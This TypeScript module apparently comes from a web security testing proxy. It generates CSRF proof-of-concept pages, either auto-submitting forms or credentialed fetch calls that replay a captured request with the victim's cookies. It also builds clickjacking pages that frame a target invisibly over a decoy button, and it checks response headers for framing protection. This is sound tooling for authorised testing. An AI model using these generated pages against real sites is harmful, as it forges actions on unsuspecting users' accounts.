import { type MessageSelection, registerMessageAction } from "./messageActions";
import type { RawRequest } from "./rawHttp";

export type CsrfTechnique = "auto" | "form" | "text_plain_form" | "fetch";

export interface CsrfOptions {
  technique: CsrfTechnique;
  autoSubmit: boolean;
}

export interface CsrfPoc {
  html: string;
  /** Technique actually used after resolving "auto". */
  technique: Exclude<CsrfTechnique, "auto">;
  notes: string[];
}

function escapeHtml(text: string): string {
  return text
    .replace(/&/g, "&amp;")
    .replace(/</g, "&lt;")
    .replace(/>/g, "&gt;")
    .replace(/"/g, "&quot;")
    .replace(/'/g, "&#39;");
}

function header(request: RawRequest, name: string): string {
  return Object.entries(request.headers).find(([k]) => k.toLowerCase() === name)?.[1] ?? "";
}

function hiddenInput(name: string, value: string): string {
  return `      <input type="hidden" name="${escapeHtml(name)}" value="${escapeHtml(value)}" />`;
}

/** Name/value fields of a multipart body; file parts keep their text content. */
export function parseMultipart(body: string, contentType: string): Array<[string, string]> {
  const boundary = /boundary="?([^";]+)"?/i.exec(contentType)?.[1];
  if (!boundary) return [];
  const fields: Array<[string, string]> = [];
  for (const part of body.split(`--${boundary}`)) {
    const split = part.indexOf("\r\n\r\n") >= 0 ? "\r\n\r\n" : "\n\n";
    const at = part.indexOf(split);
    if (at < 0) continue;
    const head = part.slice(0, at);
    const name = /name="([^"]*)"/i.exec(head)?.[1];
    if (name === undefined) continue;
    const value = part.slice(at + split.length).replace(/\r?\n$/, "");
    fields.push([name, value]);
  }
  return fields;
}

function pageShell(title: string, body: string): string {
  return [
    "<!DOCTYPE html>",
    "<html>",
    "  <head>",
    `    <meta charset="utf-8" />`,
    `    <title>${escapeHtml(title)}</title>`,
    "  </head>",
    "  <body>",
    body,
    "  </body>",
    "</html>",
    "",
  ].join("\n");
}

/**
 * An HTML page that makes a victim's browser send `request` with their cookies.
 * Browsers can only send GET/POST forms with three content types without CORS; other shapes
 * fall back to `fetch`, which only works if the target's CORS policy allows it.
 */
export function buildCsrfPoc(request: RawRequest, options: CsrfOptions): CsrfPoc {
  const method = request.method.toUpperCase();
  const contentType = header(request, "content-type").toLowerCase();
  const url = new URL(request.url);
  const notes: string[] = [];
  const formable = method === "GET" || method === "POST";
  const simpleType =
    !contentType ||
    contentType.startsWith("application/x-www-form-urlencoded") ||
    contentType.startsWith("multipart/form-data") ||
    contentType.startsWith("text/plain");

  let technique: Exclude<CsrfTechnique, "auto">;
  if (options.technique !== "auto") technique = options.technique;
  else if (!formable) technique = "fetch";
  else if (simpleType || method === "GET") technique = "form";
  else technique = "text_plain_form";

  if (!formable && technique !== "fetch") {
    notes.push(`HTML forms can't send ${method}; using fetch instead.`);
    technique = "fetch";
  }
  if (header(request, "authorization")) {
    notes.push(
      "The request carries an Authorization header. Browsers don't add it automatically, so a cross-site request will be missing it.",
    );
  }
  const submit = options.autoSubmit
    ? ["    <script>", "      document.forms[0].submit();", "    </script>"]
    : [];

  if (technique === "fetch") {
    const headers = Object.fromEntries(
      Object.entries(request.headers).filter(
        ([k]) =>
          !["cookie", "host", "content-length", "origin", "referer"].includes(k.toLowerCase()),
      ),
    );
    if (!simpleType || !formable) {
      notes.push(
        "This request needs a CORS preflight; it only succeeds if the target allows your origin with credentials.",
      );
    }
    const call = [
      `fetch(${JSON.stringify(request.url)}, {`,
      `        method: ${JSON.stringify(method)},`,
      `        credentials: "include",`,
      `        headers: ${JSON.stringify(headers)},`,
      method === "GET" || method === "HEAD" ? "" : `        body: ${JSON.stringify(request.body)},`,
      "      });",
    ].filter(Boolean);
    const body = options.autoSubmit
      ? ["    <script>", `      ${call.join("\n")}`, "    </script>"]
      : [
          `    <button type="button" onclick="send()">Send request</button>`,
          "    <script>",
          "      function send() {",
          `      ${call.join("\n")}`,
          "      }",
          "    </script>",
        ];
    return { html: pageShell("CSRF PoC", body.join("\n")), technique, notes };
  }

  let action = request.url;
  let enctype = "";
  let inputs: string[] = [];
  if (technique === "text_plain_form") {
    enctype = ` enctype="text/plain"`;
    // text/plain forms send `name=value`; split the body at its first "=" (or add one at the
    // end) so the server receives the original bytes plus at most one "=".
    const at = request.body.indexOf("=");
    const [name, value] =
      at >= 0 ? [request.body.slice(0, at), request.body.slice(at + 1)] : [request.body, ""];
    inputs = [hiddenInput(name, value)];
    if (at < 0) notes.push(`The body is sent with a trailing "=" (text/plain form encoding).`);
    if (contentType && !contentType.startsWith("text/plain")) {
      notes.push(
        `The server receives Content-Type text/plain instead of ${contentType}; this only works if it doesn't check the type.`,
      );
    }
  } else if (method === "GET") {
    url.search = "";
    action = url.toString();
    inputs = [...new URL(request.url).searchParams].map(([k, v]) => hiddenInput(k, v));
  } else if (contentType.startsWith("multipart/form-data")) {
    enctype = ` enctype="multipart/form-data"`;
    inputs = parseMultipart(request.body, header(request, "content-type")).map(([k, v]) =>
      hiddenInput(k, v),
    );
  } else {
    inputs = [...new URLSearchParams(request.body)].map(([k, v]) => hiddenInput(k, v));
  }
  const form = [
    `    <form action="${escapeHtml(action)}" method="${method}"${enctype}>`,
    ...inputs,
    `      <input type="submit" value="Submit request" />`,
    "    </form>",
    ...submit,
  ].join("\n");
  return { html: pageShell("CSRF PoC", form), technique, notes };
}

export interface ClickjackOptions {
  targetUrl: string;
  /** 0 hides the framed page, 1 shows it fully. */
  opacity: number;
  width: number;
  height: number;
  decoyText: string;
  decoyX: number;
  decoyY: number;
}

export const defaultClickjackOptions = (targetUrl = ""): ClickjackOptions => ({
  targetUrl,
  opacity: 0.3,
  width: 1000,
  height: 700,
  decoyText: "Click here",
  decoyX: 200,
  decoyY: 200,
});

/** A page that frames the target invisibly over a decoy button. */
export function buildClickjackPoc(options: ClickjackOptions): string {
  const opacity = Math.min(1, Math.max(0, options.opacity));
  const body = [
    "    <style>",
    "      body { margin: 0; font-family: sans-serif; }",
    `      #target { position: absolute; top: 0; left: 0; width: ${options.width}px; height: ${options.height}px; opacity: ${opacity}; z-index: 2; border: 0; }`,
    `      #decoy { position: absolute; top: ${options.decoyY}px; left: ${options.decoyX}px; z-index: 1; padding: 12px 20px; }`,
    "    </style>",
    `    <button id="decoy">${escapeHtml(options.decoyText)}</button>`,
    `    <iframe id="target" src="${escapeHtml(options.targetUrl)}"></iframe>`,
  ].join("\n");
  return pageShell("Clickjacking PoC", body);
}

export type FramingVerdict =
  | { kind: "blocked"; reason: string }
  | { kind: "partial"; reason: string }
  | { kind: "unprotected"; reason: string };

/** What the response headers say about being framed by another site. */
export function framingVerdict(headers: Record<string, string>): FramingVerdict {
  const get = (name: string) =>
    Object.entries(headers)
      .find(([k]) => k.toLowerCase() === name)?.[1]
      ?.trim() ?? "";
  const csp = get("content-security-policy");
  const ancestors = /frame-ancestors\s+([^;]*)/i.exec(csp)?.[1]?.trim();
  if (ancestors !== undefined) {
    if (/^'none'$/i.test(ancestors) || /^'self'$/i.test(ancestors)) {
      return { kind: "blocked", reason: `CSP frame-ancestors ${ancestors}` };
    }
    if (ancestors.includes("*")) {
      return { kind: "unprotected", reason: `CSP frame-ancestors allows ${ancestors}` };
    }
    return { kind: "partial", reason: `CSP frame-ancestors limits framing to ${ancestors}` };
  }
  const xfo = get("x-frame-options").toUpperCase();
  if (xfo === "DENY" || xfo === "SAMEORIGIN") {
    return { kind: "blocked", reason: `X-Frame-Options ${xfo}` };
  }
  if (xfo)
    return { kind: "partial", reason: `X-Frame-Options ${xfo} is not a value browsers enforce` };
  return { kind: "unprotected", reason: "No X-Frame-Options or CSP frame-ancestors header" };
}

export type PocSeed =
  | { kind: "csrf"; request: RawRequest }
  | { kind: "clickjack"; url: string; responseHeaders?: Record<string, string> };

// Hand-off from a message action to the PoC pane, which may not be mounted yet.
let pendingSeed: PocSeed | null = null;
const seedListeners = new Set<(seed: PocSeed) => void>();

export function takePendingPocSeed(): PocSeed | null {
  const seed = pendingSeed;
  pendingSeed = null;
  return seed;
}

export function onPocSeed(listener: (seed: PocSeed) => void): () => void {
  seedListeners.add(listener);
  return () => seedListeners.delete(listener);
}

function offerSeed(seed: PocSeed) {
  if (seedListeners.size === 0) pendingSeed = seed;
  for (const listener of seedListeners) listener(seed);
}

/** "Generate CSRF PoC" and "Generate clickjacking PoC" on stored or raw requests. */
export function registerPocMessageActions(openPane: () => void): () => void {
  const accepts = (selection: MessageSelection) =>
    !selection.analysisOnly && selection.ref.kind !== "intercept";
  const disposers = [
    registerMessageAction({
      id: "csrf_poc",
      label: "Generate CSRF PoC",
      group: "send",
      accepts,
      run: (_, message) => {
        if (!message.request) throw new Error("This message has no request to replay.");
        offerSeed({ kind: "csrf", request: message.request });
        openPane();
      },
    }),
    registerMessageAction({
      id: "clickjack_poc",
      label: "Generate clickjacking PoC",
      group: "send",
      accepts,
      run: (_, message) => {
        offerSeed({
          kind: "clickjack",
          url: message.url,
          responseHeaders: message.response?.headers,
        });
        openPane();
      },
    }),
  ];
  return () => {
    for (const dispose of disposers) dispose();
  };
}
